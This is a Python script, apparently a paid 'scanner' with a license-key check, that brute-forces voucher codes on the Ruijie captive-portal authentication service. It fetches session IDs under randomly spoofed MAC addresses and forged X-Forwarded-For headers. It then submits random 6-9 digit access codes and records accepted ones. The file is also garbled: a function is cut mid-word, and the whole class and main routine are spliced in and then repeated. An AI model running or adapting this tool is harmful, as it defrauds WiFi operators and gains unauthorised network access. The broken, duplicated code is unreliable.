#!/usr/bin/env python3
"""
Ruijie Voucher Scanner v17.0 - Kenobe EDITION (Auto-Login)
"""

import os
import sys
import json
import asyncio
import aiohttp
import re
import time
import socket
import requests
import urllib3
import random
import string
import hmac
import hashlib
from datetime import datetime
from urllib.parse import urlparse, parse_qs, quote

from rich.console import Console
from rich.layout import Layout
from rich.panel import Panel
from rich.live import Live
from rich.table import Table
from rich.align import Align
from rich.text import Text
from rich.box import HEAVY, ROUNDED, DOUBLE
from rich.prompt import Prompt

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ==========================================
# 🔐 AUTO-LOGIN LICENSE SYSTEM
# ==========================================
SECRET_KEY = b"RuijieScanner_Secret_2024!@#"  
LICENSE_FILE = ".shwe_license"

def check_license():
    if os.path.exists(LICENSE_FILE):
        try:
            with open(LICENSE_FILE, "r") as f:
                data = json.load(f)
                key = data.get("key", "")
                code, exp_str, sig = key.split("-")
                expiry = int(exp_str)
                expected_sig = hmac.new(SECRET_KEY, f"{code}-{exp_str}".encode(), hashlib.sha256).hexdigest()[:10].upper()
                
                if hmac.compare_digest(sig, expected_sig) and time.time() < expiry:
                    console.print("[bold green][+] License Validated. Auto-logging in...[/bold green]")
                    time.sleep(1)
                    return True
        except Exception: pass

    console.print(Panel(Text("🔒 SHWE MYANMAR ACTIVATION", style="bold red", justify="center"), border_style="red", box=HEAVY))
    user_key = input("[yellow]>> Enter your Key: [/yellow]").strip()

    try:
        code, exp_str, sig = user_key.split("-")
        expiry = int(exp_str)
        expected_sig = hmac.new(SECRET_KEY, f"{code}-{expiry}".encode(), hashlib.sha256).hexdigest()[:10].upper()
        
        if hmac.compare_digest(sig, expected_sig) and time.time() < expiry:
            with open(LICENSE_FILE, "w") as f:
                json.dump({"key": user_key, "expiry": expiry}, f)
            console.print("[bold green][+] Activation Successful! Saving for this device.[/bold green]")
            time.sleep(1)
            return True
        else:
            console.print("[bold red][-] Invalid or Expired Key![/bold red]")
            return False
    except Exception:
        console.print("[bold red][-] Invalid Key Format![/bold red]")
        return False

# ==========================================
# 🚀 MAIN SCANNER CODE
# ==========================================

CONCURRENCY = 5
TIMEOUT = 10
SID_POOL_MAX = 10

console = Console()
OUI_POOL = ["e8:7e:ef", "64:CC:2E", "78:11:DC", "50:8F:4C"]

def clear_screen(): os.system('cls' if os.name == 'nt' else 'clear')
def fmt_elapsed(seconds):
    seconds = int(seconds)
    h, m, s = seconds // 3600, (seconds % 3600) // 60, seconds % 60
    return f"{h:02d}:{m:02d}:{s:02d}"

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    ex
class VoucherScanner:
    def __init__(self, length=6):
        self.length = length
        self.sid_pool = asyncio.Queue(maxsize=SID_POOL_MAX)
        self._stop = False
        self._display_active = False
        self._live = None
        self.total_requests = 0
        self.start_time = time.time()
        self.logs = [] 

        self._state = {
            'checked': 0, 'speed': 0, 'found': [], 'status': 'Init...', 
            'current_code': '----', 'sid_pool': 0
        }

        self.params = {
            "stage": "portal", "gw_id": "c4b25beca4a2", "gw_sn": "H1U408R00695A",
            "gw_address": "192.168.20.1", "gw_port": "2060", "ip": "192.168.20.32",
            "mac": "e8:7e:ef:c7:e9:d0", "slot_num": "15", "nasip": "100.122.36.196",
            "ssid": "VLAN20", "ustate": "0", "mac_req": "1",
            "url": "http://connectivitycheck.gstatic.com/generate_204",
            "chap_id": r"\103", "chap_challenge": r"\107\135\253\344\016\234\123\251\302\363\122\170\342\052\244\031"
        }

    def _gen_mac(self):
        oui = random.choice(OUI_POOL)
        return f"{oui}:{random.randint(0x00,0xff):02x}:{random.randint(0x00,0xff):02x}:{random.randint(0x00,0xff):02x}".lower()

    def generate_voucher(self):
        return str(random.randint(0, 10**self.length - 1)).zfill(self.length)

    def make_layout(self):
        s = self._state
        layout = Layout()
        layout.split_column(Layout(name="header", size=6), Layout(name="live", size=3), Layout(name="logs", ratio=1), Layout(name="hits", ratio=1))
        
        logo = Text()
        logo.append(" ⚡ SHWE MYANMAR EDITION ⚡ \n", style="bold yellow on red")
        logo.append(f"RUIJIE SCANNER v17.0 - {self.length} DIGITS\n", style="bold cyan")
        sub = Text(f"SID Pool: {s['sid_pool']} | Status: {s['status']}", style="bold green", justify="center")
        layout["header"].update(Panel(Align.center(Text.assemble(logo, sub)), border_style="magenta", box=DOUBLE))

        live_grid = Table.grid(padding=0, expand=True)
        for _ in range(4): live_grid.add_column(ratio=2)
        live_grid.add_row(
            Panel(Align.center(Text(s['current_code'], style="bold green")), title="Code", border_style="green", box=HEAVY),
            Panel(Align.center(Text(f"{s['checked']:,}", style="bold cyan")), title="Checked", border_style="cyan", box=HEAVY),
            Panel(Align.center(Text(f"{s['speed']:,}/min", style="bold yellow")), title="Speed", border_style="yellow", box=HEAVY),
            Panel(Align.center(Text(f"{len(s['found'])}", style="bold magenta")), title="Hits", border_style="magenta", box=HEAVY),
        )
        layout["live"].update(live_grid)

        log_text = Text()
        for log in self.logs[-10:]:
            log_text.append(f"{log}\n", style="dim white")
        
        if not self.logs:
            log_text.append("Waiting for server response...\n", style="dim yellow")
            
        layout["logs"].update(Panel(log_text, title="[bold blue]SERVER RESPONSES (DEBUG)[/]", border_style="blue", box=ROUNDED))

        hits_table = Table(show_header=True, header_style="bold magenta", expand=True, box=ROUNDED)
        hits_table.add_column("Type", width=9, justify="center")
        hits_table.add_column("Time", width=9, justify="center")
        hits_table.add_column("Voucher", justify="center")

        for v, t in s['found']:
            hits_table.add_row("[bold green]FOUND[/bold green]", f"[dim]{t}[/dim]", v)

        if not s['found']:
            hits_table.add_row("", "", "[dim]No hits yet...[/dim]")

        layout["hits"].update(Panel(hits_table, title=f"[bold yellow]HITS DASHBOARD (F: {len(s['found'])})[/]", border_style="yellow", box=ROUNDED))
        return layout

    def _render(self):
        if not self._display_active: return
        try: self._live.update(self.make_layout())
        except Exception: pass

    async def _ui_loop(self):
        while self._display_active:
            self._state['speed'] = int(self.total_requests / ((time.time() - self.start_time) or 1) * 60)
            self._state['sid_pool'] = self.sid_pool.qsize()
            self._render()
            await asyncio.sleep(0.5)

    def _record_hit(self, voucher):
        clock = datetime.now().strftime("%H:%M:%S")
        try:
            with open("found_ruijie.txt", "a") as f:
                f.write(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] [{clock}] [FOUND] {voucher}\n")
        except Exception: pass
        self._state['found'].append((voucher, clock))
        self.logs.append(f"[bold green]SUCCESS: {voucher}[/bold green]")

    async def sid_fetcher(self, session):
        while not self._stop:
            try:
                if self.sid_pool.full():
                    await asyncio.sleep(1)
                    continue

                mac = self._gen_mac()
                local_ip = get_local_ip()

                headers = {
                    'User-Agent': f'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Dragon-{mac}',
                    'Client-Mac': mac,
                    'X-Forwarded-For': local_ip,
                }
                
                temp_params = self.params.copy()
                temp_params['mac'] = mac
                temp_params['ip'] = local_ip
                params_str = "&".join([f"{k}={quote(str(v))}" for k, v in temp_params.items()])
                url = f"https://portal-as.ruijienetworks.com/api/auth/wifidog?{params_str}"
                
                try:
                    async with session.get(url, headers=headers, timeout=5, allow_redirects=False, ssl=False) as resp:
                        loc = resp.headers.get('Location', '')
                        if loc:
                            q = parse_qs(urlparse(loc).query)
                            sid = q.get('sessionId', [None])[0]
                            if sid:
                                await self.sid_pool.put((sid, mac, local_ip))
                                self._state['status'] = "Got SID! Scanning..."
                except Exception: pass
                await asyncio.sleep(1)
            except Exception:
                await asyncio.sleep(2)

    async def worker(self, session):
        while not self._stop:
            try:
                if self.sid_pool.empty():
                    self._state['status'] = "Waiting for SID..."
                    await asyncio.sleep(1)
                    continue

                voucher = self.generate_voucher()
                self._state['current_code'] = voucher
                
                try:
                    sid, mac, local_ip = await asyncio.wait_for(self.sid_pool.get(), timeout=2.0)
                except asyncio.TimeoutError:
                    continue

                url = f"https://portal-as.ruijienetworks.com/api/auth/voucher/?lang=en_US"
                headers = {
                    'User-Agent': f'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Dragon-{mac}',
                    'Content-Type': 'application/json',
                    'Client-Mac': mac,
                    'X-Forwarded-For': local_ip,
                }
                data = {
                    "accessCode": voucher,
                    "sessionId": sid,
                    "apiVersion": "2",
                    "authCode": "ABCD"
                }
                
                try:
                    async with session.post(url, json=data, headers=headers, timeout=TIMEOUT, ssl=False) as r:
                        self.total_requests += 1
                        self._state['checked'] += 1
                        
                        if r.status == 200:
                            text = await r.text()
                            clean_text = text.strip().replace('\n', ' ')[:50]
                            self.logs.append(f"{voucher} => {clean_text}")
                            
                            low = text.lower()
                            if '"success":true' in low or '"authresult":"1"' in low or '"respcode":0' in low or '"code":0' in low:
                                self._record_hit(voucher)
                except Exception as e:
                    self.logs.append(f"[red]{voucher} => Error: {str(e)[:20]}[/red]")

                await asyncio.sleep(1.5) 
            except Exception:
                await asyncio.sleep(2)

    async def run(self):
        clear_screen()
        self._display_active = True
        self._live = Live(self.make_layout(), console=console, screen=True, refresh_per_second=10)
        
        while True:
            try:
                self._state['status'] = "Connecting..."
                self._render()
                
                async with aiohttp.ClientSession() as session:
                    with self._live:
                        tasks = []
                        for _ in range(CONCURRENCY):
                            tasks.append(asyncio.create_task(self.worker(session)))
                        for _ in range(2):
                            tasks.append(asyncio.create_task(self.sid_fetcher(session)))
                        tasks.append(asyncio.create_task(self._ui_loop()))
                        
                        await asyncio.gather(*tasks)
            except Exception as e:
                self.logs.append(f"[bold red]CONNECTION LOST! Restarting...[/bold red]")
                self._render()
                await asyncio.sleep(3) 
                continue

def main():
    if not check_license(): return
    clear_screen()
    console.print(Panel(Text("⚡ SHWE MYANMAR SCANNER ⚡", style="bold yellow", justify="center"), border_style="magenta", box=HEAVY))
    
    console.print("\n[bold cyan]Select Code Length:[/bold cyan]")
    console.print("[green]1.[/green] 6 Digits")
    console.print("[green]2.[/green] 7 Digits")
    console.print("[green]3.[/green] 8 Digits")
    console.print("[green]4.[/green] 9 Digits")
    console.print("[red]0.[/red] Exit\n")
    
    length_choice = Prompt.ask("[yellow]>> Select (0-4)[/yellow]")
    if length_choice == "0": return
        
    length_map = {"1": 6, "2": 7, "3": 8, "4": 9}
    selected_length = length_map.get(length_choice, 6)
    
    console.print(f"\n[bold green][+] Selected: {selected_length} Digits[/bold green]")
    time.sleep(2)
    
    scanner = VoucherScanner(length=selected_length)
    
    try:
        asyncio.run(scanner.run())
    except KeyboardInterrupt:
        scanner._stop = True
        scanner._display_active = False
        console.print("\n[bold red]Shutting down...[/]")

if __name__ == "__main__":
    main()cept Exception: return "192.168.20.32"
class VoucherScanner:
    def __init__(self, length=6):
        self.length = length
        self.sid_pool = asyncio.Queue(maxsize=SID_POOL_MAX)
        self._stop = False
        self._display_active = False
        self._live = None
        self.total_requests = 0
        self.start_time = time.time()
        self.logs = [] 

        self._state = {
            'checked': 0, 'speed': 0, 'found': [], 'status': 'Init...', 
            'current_code': '----', 'sid_pool': 0
        }

        self.params = {
            "stage": "portal", "gw_id": "c4b25beca4a2", "gw_sn": "H1U408R00695A",
            "gw_address": "192.168.20.1", "gw_port": "2060", "ip": "192.168.20.32",
            "mac": "e8:7e:ef:c7:e9:d0", "slot_num": "15", "nasip": "100.122.36.196",
            "ssid": "VLAN20", "ustate": "0", "mac_req": "1",
            "url": "http://connectivitycheck.gstatic.com/generate_204",
            "chap_id": r"\103", "chap_challenge": r"\107\135\253\344\016\234\123\251\302\363\122\170\342\052\244\031"
        }

    def _gen_mac(self):
        oui = random.choice(OUI_POOL)
        return f"{oui}:{random.randint(0x00,0xff):02x}:{random.randint(0x00,0xff):02x}:{random.randint(0x00,0xff):02x}".lower()

    def generate_voucher(self):
        return str(random.randint(0, 10**self.length - 1)).zfill(self.length)

    def make_layout(self):
        s = self._state
        layout = Layout()
        layout.split_column(Layout(name="header", size=6), Layout(name="live", size=3), Layout(name="logs", ratio=1), Layout(name="hits", ratio=1))
        
        logo = Text()
        logo.append(" ⚡ SHWE MYANMAR EDITION ⚡ \n", style="bold yellow on red")
        logo.append(f"RUIJIE SCANNER v17.0 - {self.length} DIGITS\n", style="bold cyan")
        sub = Text(f"SID Pool: {s['sid_pool']} | Status: {s['status']}", style="bold green", justify="center")
        layout["header"].update(Panel(Align.center(Text.assemble(logo, sub)), border_style="magenta", box=DOUBLE))

        live_grid = Table.grid(padding=0, expand=True)
        for _ in range(4): live_grid.add_column(ratio=2)
        live_grid.add_row(
            Panel(Align.center(Text(s['current_code'], style="bold green")), title="Code", border_style="green", box=HEAVY),
            Panel(Align.center(Text(f"{s['checked']:,}", style="bold cyan")), title="Checked", border_style="cyan", box=HEAVY),
            Panel(Align.center(Text(f"{s['speed']:,}/min", style="bold yellow")), title="Speed", border_style="yellow", box=HEAVY),
            Panel(Align.center(Text(f"{len(s['found'])}", style="bold magenta")), title="Hits", border_style="magenta", box=HEAVY),
        )
        layout["live"].update(live_grid)

        log_text = Text()
        for log in self.logs[-10:]:
            log_text.append(f"{log}\n", style="dim white")
        
        if not self.logs:
            log_text.append("Waiting for server response...\n", style="dim yellow")
            
        layout["logs"].update(Panel(log_text, title="[bold blue]SERVER RESPONSES (DEBUG)[/]", border_style="blue", box=ROUNDED))

        hits_table = Table(show_header=True, header_style="bold magenta", expand=True, box=ROUNDED)
        hits_table.add_column("Type", width=9, justify="center")
        hits_table.add_column("Time", width=9, justify="center")
        hits_table.add_column("Voucher", justify="center")

        for v, t in s['found']:
            hits_table.add_row("[bold green]FOUND[/bold green]", f"[dim]{t}[/dim]", v)

        if not s['found']:
            hits_table.add_row("", "", "[dim]No hits yet...[/dim]")

        layout["hits"].update(Panel(hits_table, title=f"[bold yellow]HITS DASHBOARD (F: {len(s['found'])})[/]", border_style="yellow", box=ROUNDED))
        return layout

    def _render(self):
        if not self._display_active: return
        try: self._live.update(self.make_layout())
        except Exception: pass

    async def _ui_loop(self):
        while self._display_active:
            self._state['speed'] = int(self.total_requests / ((time.time() - self.start_time) or 1) * 60)
            self._state['sid_pool'] = self.sid_pool.qsize()
            self._render()
            await asyncio.sleep(0.5)

    def _record_hit(self, voucher):
        clock = datetime.now().strftime("%H:%M:%S")
        try:
            with open("found_ruijie.txt", "a") as f:
                f.write(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] [{clock}] [FOUND] {voucher}\n")
        except Exception: pass
        self._state['found'].append((voucher, clock))
        self.logs.append(f"[bold green]SUCCESS: {voucher}[/bold green]")

    async def sid_fetcher(self, session):
        while not self._stop:
            try:
                if self.sid_pool.full():
                    await asyncio.sleep(1)
                    continue

                mac = self._gen_mac()
                local_ip = get_local_ip()

                headers = {
                    'User-Agent': f'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Dragon-{mac}',
                    'Client-Mac': mac,
                    'X-Forwarded-For': local_ip,
                }
                
                temp_params = self.params.copy()
                temp_params['mac'] = mac
                temp_params['ip'] = local_ip
                params_str = "&".join([f"{k}={quote(str(v))}" for k, v in temp_params.items()])
                url = f"https://portal-as.ruijienetworks.com/api/auth/wifidog?{params_str}"
                
                try:
                    async with session.get(url, headers=headers, timeout=5, allow_redirects=False, ssl=False) as resp:
                        loc = resp.headers.get('Location', '')
                        if loc:
                            q = parse_qs(urlparse(loc).query)
                            sid = q.get('sessionId', [None])[0]
                            if sid:
                                await self.sid_pool.put((sid, mac, local_ip))
                                self._state['status'] = "Got SID! Scanning..."
                except Exception: pass
                await asyncio.sleep(1)
            except Exception:
                await asyncio.sleep(2)

    async def worker(self, session):
        while not self._stop:
            try:
                if self.sid_pool.empty():
                    self._state['status'] = "Waiting for SID..."
                    await asyncio.sleep(1)
                    continue

                voucher = self.generate_voucher()
                self._state['current_code'] = voucher
                
                try:
                    sid, mac, local_ip = await asyncio.wait_for(self.sid_pool.get(), timeout=2.0)
                except asyncio.TimeoutError:
                    continue

                url = f"https://portal-as.ruijienetworks.com/api/auth/voucher/?lang=en_US"
                headers = {
                    'User-Agent': f'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Dragon-{mac}',
                    'Content-Type': 'application/json',
                    'Client-Mac': mac,
                    'X-Forwarded-For': local_ip,
                }
                data = {
                    "accessCode": voucher,
                    "sessionId": sid,
                    "apiVersion": "2",
                    "authCode": "ABCD"
                }
                
                try:
                    async with session.post(url, json=data, headers=headers, timeout=TIMEOUT, ssl=False) as r:
                        self.total_requests += 1
                        self._state['checked'] += 1
                        
                        if r.status == 200:
                            text = await r.text()
                            clean_text = text.strip().replace('\n', ' ')[:50]
                            self.logs.append(f"{voucher} => {clean_text}")
                            
                            low = text.lower()
                            if '"success":true' in low or '"authresult":"1"' in low or '"respcode":0' in low or '"code":0' in low:
                                self._record_hit(voucher)
                except Exception as e:
                    self.logs.append(f"[red]{voucher} => Error: {str(e)[:20]}[/red]")

                await asyncio.sleep(1.5) 
            except Exception:
                await asyncio.sleep(2)

    async def run(self):
        clear_screen()
        self._display_active = True
        self._live = Live(self.make_layout(), console=console, screen=True, refresh_per_second=10)
        
        while True:
            try:
                self._state['status'] = "Connecting..."
                self._render()
                
                async with aiohttp.ClientSession() as session:
                    with self._live:
                        tasks = []
                        for _ in range(CONCURRENCY):
                            tasks.append(asyncio.create_task(self.worker(session)))
                        for _ in range(2):
                            tasks.append(asyncio.create_task(self.sid_fetcher(session)))
                        tasks.append(asyncio.create_task(self._ui_loop()))
                        
                        await asyncio.gather(*tasks)
            except Exception as e:
                self.logs.append(f"[bold red]CONNECTION LOST! Restarting...[/bold red]")
                self._render()
                await asyncio.sleep(3) 
                continue

def main():
    if not check_license(): return
    clear_screen()
    console.print(Panel(Text("⚡ SHWE MYANMAR SCANNER ⚡", style="bold yellow", justify="center"), border_style="magenta", box=HEAVY))
    
    console.print("\n[bold cyan]Select Code Length:[/bold cyan]")
    console.print("[green]1.[/green] 6 Digits")
    console.print("[green]2.[/green] 7 Digits")
    console.print("[green]3.[/green] 8 Digits")
    console.print("[green]4.[/green] 9 Digits")
    console.print("[red]0.[/red] Exit\n")
    
    length_choice = Prompt.ask("[yellow]>> Select (0-4)[/yellow]")
    if length_choice == "0": return
        
    length_map = {"1": 6, "2": 7, "3": 8, "4": 9}
    selected_length = length_map.get(length_choice, 6)
    
    console.print(f"\n[bold green][+] Selected: {selected_length} Digits[/bold green]")
    time.sleep(2)
    
    scanner = VoucherScanner(length=selected_length)
    
    try:
        asyncio.run(scanner.run())
    except KeyboardInterrupt:
        scanner._stop = True
        scanner._display_active = False
        console.print("\n[bold red]Shutting down...[/]")

if __name__ == "__main__":
    main()
